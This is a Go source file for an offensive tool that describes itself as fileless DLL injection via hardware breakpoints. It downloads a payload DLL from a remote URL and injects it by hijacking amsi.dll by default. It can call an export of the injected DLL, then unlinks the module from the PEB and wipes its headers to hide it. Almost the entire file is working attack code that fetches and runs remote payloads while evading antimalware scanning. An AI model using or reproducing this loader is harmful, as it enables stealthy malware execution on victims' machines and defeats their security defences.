package main

import (
	"flag"
	"fmt"
	"io"
	"net/http"
	"os"
	"runtime/debug"
	"unsafe"

	"github.com/carved4/go-wincall"
	"hwbp/inject"
)

const banner = `
    ╦ ╦╦ ╦╔╗ ╔═╗
    ╠═╣║║║╠╩╗╠═╝
    ╩ ╩╚╩╝╚═╝╩  
    fileless dll injection via hwbp
    github.com/carved4
`

func main() {
	fmt.Println(banner)

	targetDll := flag.String("target", "amsi.dll", "target dll to hijack (e.g., amsi.dll)")
	payloadURL := flag.String("url", "", "url to download payload dll bytes")
	dumpPEB := flag.Bool("peb", false, "dump peb modules after injection")
	callExport := flag.String("call", "", "call an exported function after injection")
	flag.Parse()

	if *payloadURL == "" {
		fmt.Println("usage: hwbp -url <payload_url> [-target <target.dll>] [-peb] [-call <export>]")
		fmt.Println()
		fmt.Println("options:")
		fmt.Println("  -url        url to download payload dll bytes (required)")
		fmt.Println("  -target     target dll to hijack (default: amsi.dll)")
		fmt.Println("  -peb        dump peb loaded modules after injection")
		fmt.Println("  -call       call an exported function from the injected dll")
		fmt.Println()
		fmt.Println("examples:")
		fmt.Println("  hwbp -url https://example.com/payload.dll -target amsi.dll")
		fmt.Println("  hwbp -url https://example.com/payload.dll -peb")
		fmt.Println("  hwbp -url https://example.com/payload.dll -call MessageBoxThread")
		os.Exit(1)
	}

	fmt.Printf("[+] target dll: %s\n", *targetDll)
	fmt.Printf("[+] payload url: %s\n", *payloadURL)
	fmt.Println()

	// disable gc during critical section
	debug.SetGCPercent(-1)
	defer debug.SetGCPercent(100)

	// download payload bytes
	fmt.Println("[*] downloading payload bytes...")
	peBytes, downloadErr := downloadPayload(*payloadURL)
	if downloadErr != nil {
		fmt.Printf("[-] failed to download payload: %v\n", downloadErr)
		os.Exit(1)
	}
	fmt.Printf("[+] downloaded %d bytes\n", len(peBytes))
	fmt.Println()

	// inject
	err := inject.InjectDLL(peBytes, *targetDll)
	if err != nil {
		fmt.Printf("[-] injection failed: %v\n", err)
		os.Exit(1)
	}

	fmt.Println("[+] injection successful!")
	fmt.Println()

	// call export if requested - BEFORE stealth (need headers for export resolution)
	if *callExport != "" {
		fmt.Printf("[*] calling export: %s\n", *callExport)
		callExportedFunc(*callExport)
	}

	// cleanup: unlink from peb + wipe headers
	inject.Cleanup(*targetDll)

	// dump peb if requested - after stealth to show module is hidden
	if *dumpPEB {
		fmt.Println()
		dumpPEBModules()
	}
}

func callExportedFunc(funcName string) {
	// use base address directly from inject package (not GetModuleHandleW)
	baseAddr := inject.GetBaseAddress()
	if baseAddr == 0 {
		fmt.Println("[-] no mapped payload found")
		return
	}
	fmt.Printf("[+] payload base: 0x%x\n", baseAddr)

	// resolve export using wincall's hash-based resolution
	procAddr := wincall.GetFunctionAddress(baseAddr, wincall.GetHash(funcName))

	if procAddr == 0 {
		fmt.Printf("[-] failed to resolve export: %s\n", funcName)
		return
	}
	fmt.Printf("[+] %s address: 0x%x\n", funcName, procAddr)

	// call the function
	fmt.Printf("[*] calling %s()...\n", funcName)
	ret, _, _ := wincall.CallG0(procAddr)
	fmt.Printf("[+] function returned: %d\n", ret)
}

// peb structures
type ListEntry struct {
	Flink uintptr
	Blink uintptr
}

type LdrDataTableEntry struct {
	InLoadOrderLinks           ListEntry
	InMemoryOrderLinks         ListEntry
	InInitializationOrderLinks ListEntry
	DllBase                    uintptr
	EntryPoint                 uintptr
	SizeOfImage                uint32
	_                          uint32
	FullDllName                UnicodeString
	BaseDllName                UnicodeString
}

type UnicodeString struct {
	Length        uint16
	MaximumLength uint16
	_             uint32
	Buffer        uintptr
}

func dumpPEBModules() {
	fmt.Println("[*] peb loaded modules:")
	fmt.Printf("    %-18s %-10s %s\n", "base address", "size", "module name")
	fmt.Println("    " + "─────────────────────────────────────────────────────────────────")

	currentProcess := uintptr(0xFFFFFFFFFFFFFFFF)

	type ProcessBasicInformation struct {
		ExitStatus                   uintptr
		PebBaseAddress               uintptr
		AffinityMask                 uintptr
		BasePriority                 int32
		_                            uint32
		UniqueProcessId              uintptr
		InheritedFromUniqueProcessId uintptr
	}

	var pbi ProcessBasicInformation
	var returnLength uint32

	status, _, _ := wincall.Call("ntdll.dll", "NtQueryInformationProcess",
		currentProcess,
		0,
		uintptr(unsafe.Pointer(&pbi)),
		uintptr(unsafe.Sizeof(pbi)),
		uintptr(unsafe.Pointer(&returnLength)),
	)

	if status != 0 {
		fmt.Printf("[-] ntqueryinformationprocess failed: 0x%x\n", status)
		return
	}

	pebAddr := pbi.PebBaseAddress
	ldrAddr := *(*uintptr)(unsafe.Pointer(pebAddr + 0x18))
	if ldrAddr == 0 {
		fmt.Println("[-] peb.ldr is null")
		return
	}

	listHead := ldrAddr + 0x10
	firstEntry := *(*uintptr)(unsafe.Pointer(listHead))

	current := firstEntry
	count := 0

	for current != listHead && count < 200 {
		entry := (*LdrDataTableEntry)(unsafe.Pointer(current))

		if entry.DllBase != 0 {
			moduleName := readUnicodeString(&entry.BaseDllName)
			fmt.Printf("    0x%016X %-10d %s\n", entry.DllBase, entry.SizeOfImage, moduleName)
		}

		current = entry.InLoadOrderLinks.Flink
		count++
	}

	fmt.Println()
	fmt.Printf("[+] total modules: %d\n", count)
}

func readUnicodeString(us *UnicodeString) string {
	if us.Buffer == 0 || us.Length == 0 {
		return "<unknown>"
	}

	chars := make([]uint16, us.Length/2)
	for i := range chars {
		chars[i] = *(*uint16)(unsafe.Pointer(us.Buffer + uintptr(i*2)))
	}

	runes := make([]rune, len(chars))
	for i, c := range chars {
		runes[i] = rune(c)
	}
	return string(runes)
}

// downloadPayload fetches dll bytes from a url
func downloadPayload(url string) ([]byte, error) {
	resp, err := http.Get(url)
	if err != nil {
		return nil, fmt.Errorf("http get failed: %v", err)
	}
	defer resp.Body.Close()

	if resp.StatusCode != http.StatusOK {
		return nil, fmt.Errorf("http status %d: %s", resp.StatusCode, resp.Status)
	}

	peBytes, err := io.ReadAll(resp.Body)
	if err != nil {
		return nil, fmt.Errorf("failed to read response body: %v", err)
	}

	return peBytes, nil
}
